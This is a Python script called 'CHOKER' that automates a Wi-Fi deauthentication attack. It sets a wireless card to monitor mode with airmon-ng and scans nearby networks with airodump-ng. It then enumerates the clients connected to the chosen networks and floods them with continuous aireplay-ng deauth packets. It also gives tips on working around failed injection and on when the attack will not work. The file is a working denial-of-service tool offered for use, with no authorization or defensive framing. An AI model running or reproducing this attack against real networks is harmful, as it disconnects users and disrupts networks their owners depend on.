'''
CHOKER - A simple tool to choke Wi-Fi networks by sending deauthentication packets.
Author: Cybertron
'''

import os
import csv
import time
import shutil
import subprocess
import signal
import sys

nw_file = 'networks'
skull = '''
[bold red]

                             ,--.
                            {    }
                            K,   }
                           /  ~Y`
                      ,   /   /
                     {_'-K.__/
                       `/-.__L._
                       /  ' /`\_}
                      /  ' /
              ____   /  ' /
       ,-'~~~~    ~~/  ' /_                    ░▒▓██████▓▒░░▒▓█▓▒░░▒▓█▓▒░░▒▓██████▓▒░░▒▓█▓▒░░▒▓█▓▒░▒▓████████▓▒░▒▓███████▓▒░  
    , '             ``~~~  ',                 ░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░      ░▒▓█▓▒░░▒▓█▓▒░ 
   (                        Y                 ░▒▓█▓▒░      ░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░      ░▒▓█▓▒░░▒▓█▓▒░ 
  {                         I                 ░▒▓█▓▒░      ░▒▓████████▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓███████▓▒░░▒▓██████▓▒░ ░▒▓███████▓▒░  
 {      -                    `,               ░▒▓█▓▒░      ░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░      ░▒▓█▓▒░░▒▓█▓▒░ 
 |       ',                   )               ░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░░▒▓█▓▒░▒▓█▓▒░      ░▒▓█▓▒░░▒▓█▓▒░ 
 |        |   ,..__      __. Y                 ░▒▓██████▓▒░░▒▓█▓▒░░▒▓█▓▒░░▒▓██████▓▒░░▒▓█▓▒░░▒▓█▓▒░▒▓████████▓▒░▒▓█▓▒░░▒▓█▓▒░
 |    .,_./  Y ' / ^Y   J   )|
 \           |' /   |   |   ||
  \          L_/    . _ (_,.'(
   \,   ,      ^^""' / |      )
     \_  \          /,L]     /
       '-_~-,       ` `   ./`
          `'{_            )
              ^^\..___,.--`     Cybertron
 
[/bold red]
'''

# check and install required packages
def setup_pkgs():
    def is_installed(pkg):
        return shutil.which(pkg) is not None
    def install_pkg(pkg):
        subprocess.call(['sudo', 'apt-get', 'install', '-y', pkg], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    def install_py_pkg(pkg):
        subprocess.call(['pip3', 'install', pkg], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    if not is_installed('airmon-ng'):
        print('[blue][!] Installing aircrack-ng package...[/blue]')
        install_pkg('aircrack-ng')

    try:
        import rich
    except ImportError:
        print('[blue][+] Installing rich package...[/blue]')
        install_py_pkg('rich')
    
setup_pkgs()

#=============================

from rich import print
from rich.table import Table
from rich.live import Live

#=============================

def run(cmd):
    return subprocess.getoutput(cmd)

def require_root():
    # aireplay/airodump need root; fail fast with clear message
    if os.geteuid() != 0:
        print("[red][!] This tool must be run as root (sudo).[/red]")
        sys.exit(1)

def clean():
    os.system('clear' if os.name == 'posix' else 'cls')

def banner():
    print(skull)

def cleanup():
    # Clean up all generated files
    import glob
    for f in glob.glob(f"{nw_file}*"):
        try:
            os.remove(f)
        except:
            pass

#=============================

def get_interfaces():
    cmd = "iw dev | grep 'Interface' | awk '{ print $2}'"
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    interfaces = result.stdout.strip().split('\n')
    return interfaces

#=============================

def enable_monitor(iface):
    print(f'[green][+] Enabling monitor mode on {iface}...[/green]')
    subprocess.call("sudo airmon-ng check kill", shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    subprocess.call(f"sudo airmon-ng start {iface}", shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(2)
    # Get the new monitor mode interface name
    cmd = "iw dev | grep 'Interface' | awk '{ print $2}'"
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    interfaces = result.stdout.strip().split('\n')
    # Look for monitor mode interface (usually ends with 'mon' or has 'mon' in name)
    for iface_name in interfaces:
        mode_check = subprocess.run(f"iw dev {iface_name} info | grep type", shell=True, capture_output=True, text=True)
        if 'monitor' in mode_check.stdout.lower():
            print(f'[green][+] Monitor mode enabled on {iface_name}[/green]')
            return iface_name
    # Fallback: assume it's the original interface name + 'mon'
    return iface + 'mon'

#=============================

def restore_interface(iface):
    print(f'[green][+] Restoring {iface} to managed mode...[/green]')
    run(f"sudo airmon-ng stop {iface}")
    run("sudo systemctl restart NetworkManager")
    run("sudo systemctl restart wpa_supplicant")
    print('[green][+] Interface restored.[/green]')

#=============================

# continuous network scanning
def scan_networks(iface):
    print(f"\n[bold green][+] Scanning for networks on {iface}... Press Ctrl+C to stop.[/bold green]")
    print("[bold cyan]Press Ctrl+C when you see the target network.[/bold cyan]")
    print("[bold magenta]Tip:[/bold magenta] Let the scan run for at least 10-15 seconds for better detection.")
    print("[bold yellow]Note:[/bold yellow] Scanning all channels. If no networks appear, there may be driver issues.\n")

    # Check if interface exists and is in monitor mode
    check_cmd = f"iw dev {iface} info"
    result = subprocess.run(check_cmd, shell=True, capture_output=True, text=True)
    if result.returncode != 0:
        print(f"[red][!] Error: Interface {iface} not found![/red]")
        print(f"[yellow]Available interfaces:[/yellow]")
        subprocess.run("iw dev", shell=True)
        return

    if 'monitor' not in result.stdout.lower():
        print(f"[red][!] Warning: Interface {iface} may not be in monitor mode![/red]")
        print(f"[yellow]Interface info:[/yellow]\n{result.stdout}")

    # Create log file for airodump-ng output
    log_file = open('airodump_debug.log', 'w')
    # Add --band abg to scan all bands, and add a longer dwell time per channel
    process = subprocess.Popen(["sudo", "airodump-ng", "--band", "abg", "--output-format", "csv", "-w", nw_file, iface], stdout=log_file, stderr=subprocess.STDOUT, preexec_fn=os.setsid)

    # Wait a moment and check if process started successfully
    time.sleep(0.5)
    if process.poll() is not None:
        log_file.close()
        with open('airodump_debug.log', 'r') as f:
            print(f"[red][!] Airodump-ng failed to start![/red]")
            print(f"[yellow]Error output:[/yellow]\n{f.read()}")
        return

    try:
        with Live(refresh_per_second=1, screen=True) as live:
            iteration = 0
            while True:
                iteration += 1
                table = Table(title= "[bold magenta]Detected Wi-Fi Networks[/bold magenta]")
                table.add_column("Index", justify="center", style="bold yellow")
                table.add_column("ESSID", overflow="fold", style="bold cyan")
                table.add_column("BSSID", style="red")
                table.add_column("Channel", justify="center", style="green")
                table.add_column("PWR", justify="center", style="blue")
                nets = parse_networks()

                # Add debug info every 5 seconds
                csv_exists = os.path.exists(nw_file + '-01.csv')
                csv_size = os.path.getsize(nw_file + '-01.csv') if csv_exists else 0

                if nets:
                    for idx, net in enumerate(nets):
                        table.add_row(str(idx + 1), net['essid'], net['bssid'], net['ch'], net['pwr'])
                else:
                    status_msg = f"[red]scanning... ({iteration}s)[/red]"
                    if iteration % 5 == 0:
                        status_msg += f"\n[dim]CSV: {csv_size}B, PID: {process.pid}[/dim]"
                    table.add_row("-", status_msg, "-", "-", "-")
                live.update(table)
                time.sleep(1)
    except KeyboardInterrupt:
        print("\n[bold green][+]Scanning stopped by user.[/bold green]")
    except Exception as e:
        print(f'[red]An error occurred: {e}[/red]')
    finally:
        os.killpg(os.getpgid(process.pid), signal.SIGTERM)
        time.sleep(1)
        log_file.close()

        # Show CSV file info for debugging
        csv_file = nw_file + '-01.csv'
        if os.path.exists(csv_file):
            size = os.path.getsize(csv_file)
            print(f"[blue][DEBUG] CSV file created: {csv_file} ({size} bytes)[/blue]")
        else:
            print(f"[red][DEBUG] CSV file not found: {csv_file}[/red]")

        # Show airodump-ng log for debugging
        if os.path.exists('airodump_debug.log'):
            with open('airodump_debug.log', 'r') as f:
                log_content = f.read()
                if log_content:
                    print(f"[yellow][DEBUG] Airodump-ng output:[/yellow]")
                    print(log_content[:500])  # Show first 500 chars
#=============================

# parse scanned networks from csv and print them in the table
def parse_networks():
    networks = []
    seen_bssids = set()  # Prevent duplicates
    try:
        with open(nw_file + '-01.csv', 'r', encoding='utf-8', errors='ignore') as f:
            reader = csv.reader(f)
            in_aps_section = False
            for row in reader:
                # Skip empty rows
                if not row or len(row) == 0:
                    continue
                # Check if we're in the APs section
                if row[0].strip() == 'BSSID':
                    in_aps_section = True
                    continue
                # Stop parsing when we hit the clients section
                if row[0].strip() == 'Station MAC':
                    break
                # Parse AP data
                if in_aps_section and len(row) >= 14:
                    bssid = row[0].strip()
                    # Skip if BSSID is empty or already seen
                    if not bssid or bssid in seen_bssids:
                        continue
                    pwr = row[8].strip()
                    ch = row[3].strip()
                    essid = row[13].strip()
                    # Only add networks with valid ESSID
                    if essid and essid != '':
                        networks.append({'essid': essid, 'bssid': bssid, 'ch': ch, 'pwr': pwr})
                        seen_bssids.add(bssid)
    except FileNotFoundError:
        pass  # File doesn't exist yet, scanning just started
    except Exception:
        pass  # Silently handle other errors during live scanning
    return networks

#=============================

# Get clients connected to an AP
def get_clients(bssid, iface, ch):
    print(f"\n[bold cyan][+] Scanning for clients on {bssid}...[/bold cyan]")

    # Set channel
    subprocess.run(f"sudo iwconfig {iface} channel {ch}", shell=True, capture_output=True)

    # Scan for clients for 10 seconds
    scan_file = "client_scan"

    process = subprocess.Popen(
        ["sudo", "airodump-ng", "-c", ch, "--bssid", bssid, "-w", scan_file, "--output-format", "csv", iface],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        preexec_fn=os.setsid
    )

    print("[yellow]Scanning for 10 seconds...[/yellow]")
    time.sleep(10)
    os.killpg(os.getpgid(process.pid), signal.SIGTERM)
    time.sleep(1)

    # Parse clients from CSV
    clients = []
    try:
        with open(f"{scan_file}-01.csv", 'r', encoding='utf-8', errors='ignore') as f:
            reader = csv.reader(f)
            in_clients_section = False
            for row in reader:
                if not row or len(row) == 0:
                    continue
                if row[0].strip() == 'Station MAC':
                    in_clients_section = True
                    continue
                if in_clients_section and len(row) >= 6:
                    client_mac = row[0].strip()
                    if client_mac and client_mac != '':
                        clients.append(client_mac)
    except:
        pass

    # Clean up scan files
    import glob
    for f in glob.glob(f"{scan_file}*"):
        try:
            os.remove(f)
        except:
            pass

    return clients

# choke selected networks
def choke(bssid, iface, ch):
    # aireplay insists on --ignore-negative-one on some drivers; define once
    IGNORE_NEG_ONE = "--ignore-negative-one"

    # Set interface to the correct channel
    print(f"\n[bold blue][+] Setting {iface} to channel {ch}...[/bold blue]")
    subprocess.run(f"sudo iwconfig {iface} channel {ch}", shell=True, capture_output=True, text=True)
    time.sleep(0.5)

    # Verify channel was set
    verify = subprocess.run(f"iwconfig {iface}", shell=True, capture_output=True, text=True)
    verify_out = verify.stdout.strip()
    print(f"[blue][DEBUG] Interface info:\n{verify_out}[/blue]")
    if f"Channel {ch}" not in verify_out and f"chan {ch}" not in verify_out.lower():
        print("[red][!] Interface did not lock to target channel. Attack likely to fail.[/red]")
        print("[yellow]Hint: stop any other airodump/NetworkManager processes hopping channels.[/yellow]")

    # Test packet injection with a quick test
    print("\n[bold yellow][+] Testing packet injection...[/bold yellow]")
    try:
        # Use a shorter test - just check if aireplay can run
        test_result = subprocess.run(
            f"timeout 3 sudo aireplay-ng {IGNORE_NEG_ONE} --test {iface}",
            shell=True,
            capture_output=True,
            text=True
        )
        # If it ran without error, injection likely works
        if test_result.returncode == 124:  # timeout exit code
            print("[bold yellow][~] Injection test timed out (adapter may be slow)[/bold yellow]")
        elif "Injection is working" in test_result.stdout:
            print("[bold green][✓] Packet injection is confirmed working![/bold green]")
        else:
            print("[bold yellow][~] Injection status unclear, continuing anyway...[/bold yellow]")
    except Exception as e:
        print(f"[bold yellow][~] Could not test injection ({str(e)}), continuing...[/bold yellow]")

    # Scan for clients
    clients = get_clients(bssid, iface, ch)

    if clients:
        print(f"[bold green][+] Found {len(clients)} client(s) connected to the AP:[/bold green]")
        for idx, client in enumerate(clients):
            print(f"  [{idx+1}] {client}")
    else:
        print("[bold yellow][!] No clients found. Will target AP only (broadcast deauth).[/bold yellow]")

    print(f"\n[bold red][!] Starting deauth attack on {bssid} (channel {ch})...[/bold red]")
    print("[bold yellow]Press Ctrl+C to stop.[/bold yellow]")

    print("\n[bold magenta]IMPORTANT NOTES:[/bold magenta]")
    print("[yellow]• If devices don't disconnect, the router likely has 802.11w (PMF) enabled[/yellow]")
    print("[yellow]• 802.11w protects against deauth attacks (common in WPA3 and newer WPA2)[/yellow]")
    print("[yellow]• Some adapters don't support proper packet injection[/yellow]")
    print("[yellow]• You should see 'Sending DeAuth' messages if the attack is running[/yellow]\n")

    try:
        if clients:
            # Attack each client individually (more effective)
            print("[bold magenta][*] Targeting specific clients...[/bold magenta]")
            processes = []
            for client in clients:
                print(f"[dim]Launching attack on {client}...[/dim]")
                # Send deauth to client (from AP perspective)
                # Show output for the first client only to verify it's working
                if len(processes) == 0:
                    # First process - show output
                    proc = subprocess.Popen(
                        ["sudo", "aireplay-ng", IGNORE_NEG_ONE, "--deauth", "0", "-a", bssid, "-c", client, iface]
                    )
                else:
                    # Other processes - hide output
                    proc = subprocess.Popen(
                        ["sudo", "aireplay-ng", IGNORE_NEG_ONE, "--deauth", "0", "-a", bssid, "-c", client, iface],
                        stdout=subprocess.DEVNULL,
                        stderr=subprocess.DEVNULL
                    )
                processes.append(proc)

            print(f"\n[bold green][✓] Launched {len(processes)} deauth attack(s)[/bold green]")
            print("[yellow]Watch above for 'Sending DeAuth' messages...[/yellow]\n")

            # Keep running until interrupted
            while True:
                time.sleep(1)
                # Check if any process died
                for proc in processes:
                    if proc.poll() is not None:
                        print("[bold red][!] A deauth process stopped unexpectedly![/bold red]")
        else:
            # Broadcast deauth (less effective but works when no clients detected)
            print("[bold magenta][*] Sending broadcast deauth packets...[/bold magenta]")
            # Show output so user can see it's working
            subprocess.call(f"sudo aireplay-ng {IGNORE_NEG_ONE} --deauth 50 -a {bssid} {iface}", shell=True)

    except KeyboardInterrupt:
        print("\n[bold green][+] Deauth attack stopped by user.[/bold green]")
        # Kill all aireplay processes
        subprocess.run("sudo pkill -9 aireplay-ng", shell=True, stderr=subprocess.DEVNULL)


#=============================

if __name__ == "__main__":
    require_root()
    selected_iface = None
    try:
        clean()
        banner()
        interfaces = get_interfaces()
        if not interfaces:
            print('[red]No wireless interfaces found. Exiting.[/red]')
            exit(1)
        print('[green]Available Wireless Interfaces:[/green]')
        for idx, iface in enumerate(interfaces):
            print(f'  [{idx}] {iface}')
        print('\n[yellow]Select an interface to enable monitor mode:[/yellow] ')
        choice = int(input(''))
        selected_iface = interfaces[choice]
        print(f'[blue][DEBUG] Original interface: {selected_iface}[/blue]')
        selected_iface = enable_monitor(selected_iface)
        print(f'[blue][DEBUG] Monitor interface: {selected_iface}[/blue]')

        # Clean up old scan files before starting new scan
        cleanup()

        scan_networks(selected_iface)
        nets = parse_networks()
        if not nets:
            print('[red][!]No networks found. Exiting.[/red]')
            restore_interface(selected_iface)
            cleanup()
            exit(1)
        print('\n[bold yellow]Select target networks to choke (comma separated indices):[/bold yellow] ')
        selections = input('').split(',')
        print(nets, selections)
        target_networks = [nets[int(idx.strip()) - 1] for idx in selections if idx.strip().isdigit() and 0 < int(idx.strip()) <= len(nets)]
        if not target_networks:
            print('[red][!]No valid networks selected. Exiting.[/red]')
            restore_interface(selected_iface)
            cleanup()
            exit(1)
        print(f'[green][+] selected network {target_networks}.[/green]')
        for target in target_networks:
            choke(target['bssid'], selected_iface, target['ch'])
    except KeyboardInterrupt:
        print('\n[red]Interrupted by user. Exiting...[/red]')
    except Exception as e:
        print(f'[red]An error occurred: {e}[/red]')
    finally:
        if selected_iface:
            restore_interface(selected_iface)
        cleanup()
